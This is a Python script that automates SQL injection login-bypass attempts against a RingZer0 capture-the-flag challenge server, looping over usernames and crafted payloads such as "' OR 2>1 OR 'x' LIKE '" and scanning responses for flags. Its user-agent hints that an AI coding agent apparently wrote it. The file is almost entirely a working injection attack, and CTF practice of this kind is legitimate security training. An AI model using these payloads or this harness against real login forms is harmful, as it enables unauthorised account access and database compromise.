#!/usr/bin/env python3
import re
import time
import urllib.parse
import urllib.request

BASE = "http://challenges.ringzer0ctf.com:10052/"


def post(username, password):
    data = urllib.parse.urlencode({"username": username, "password": password}).encode()
    req = urllib.request.Request(BASE, data=data, headers={"User-Agent": "codex-ringzer0-balanced/1.0"})
    with urllib.request.urlopen(req, timeout=8) as resp:
        html = resp.read().decode("utf-8", "replace")
    text = re.sub(r"(?is)<script.*?</script>|<style.*?</style>", " ", html)
    text = re.sub(r"(?s)<[^>]+>", " ", text)
    text = re.sub(r"\s+", " ", text).strip()
    flags = re.findall(r"FLAG-[A-Za-z0-9_{}\\-]+|FLAG\\{[^}]+\\}", html)
    marker = "FLAG" if flags else ("ILLEGAL" if "Illegal characters" in text else ("WRONG" if "Wrong username" in text else "OTHER"))
    return marker, flags, len(html), text[:1000]


def show(label, user, pw):
    try:
        marker, flags, size, text = post(user, pw)
    except Exception as exc:
        print(f"{label}: ERROR {type(exc).__name__}: {exc}", flush=True)
        return False
    print(f"{label}: {marker} size={size} u={user!r} p={pw!r} flags={flags}", flush=True)
    print(" ", text, flush=True)
    return bool(flags) or marker == "OTHER"


def main():
    users = ["noemie", "Noemie", "notadmin", "guest", "user", "test", "x", "adminx"]
    pw_payloads = [
        "' OR 2>1 OR 'x' LIKE '",
        "' OR 2<1 OR 'x' LIKE '",
        "' OR username LIKE 'admin",
        "' OR username LIKE 'admin' OR 'x' LIKE '",
        "' OR username LIKE '%admin%",
        "') OR (2>1) OR ('x' LIKE '",
        "') OR (username LIKE 'admin') OR ('x' LIKE '",
        "' OR 2>1 LIMIT 1 OR 'x' LIKE '",
    ]
    for user in users:
        for pw in pw_payloads:
            interesting = show(f"pw:{user}", user, pw)
            if interesting:
                return
            time.sleep(0.1)

    user_payloads = [
        "' OR 2>1 OR 'x' LIKE '",
        "' OR 2<1 OR 'x' LIKE '",
        "noemie' OR 2>1 OR 'x' LIKE '",
        "notadmin' OR username LIKE 'admin",
        "notadmin' OR username LIKE 'admin' OR 'x' LIKE '",
        "notadmin') OR (username LIKE 'admin') OR ('x' LIKE '",
    ]
    for user in user_payloads:
        interesting = show("user", user, "x")
        if interesting:
            return
        time.sleep(0.1)


if __name__ == "__main__":
    main()
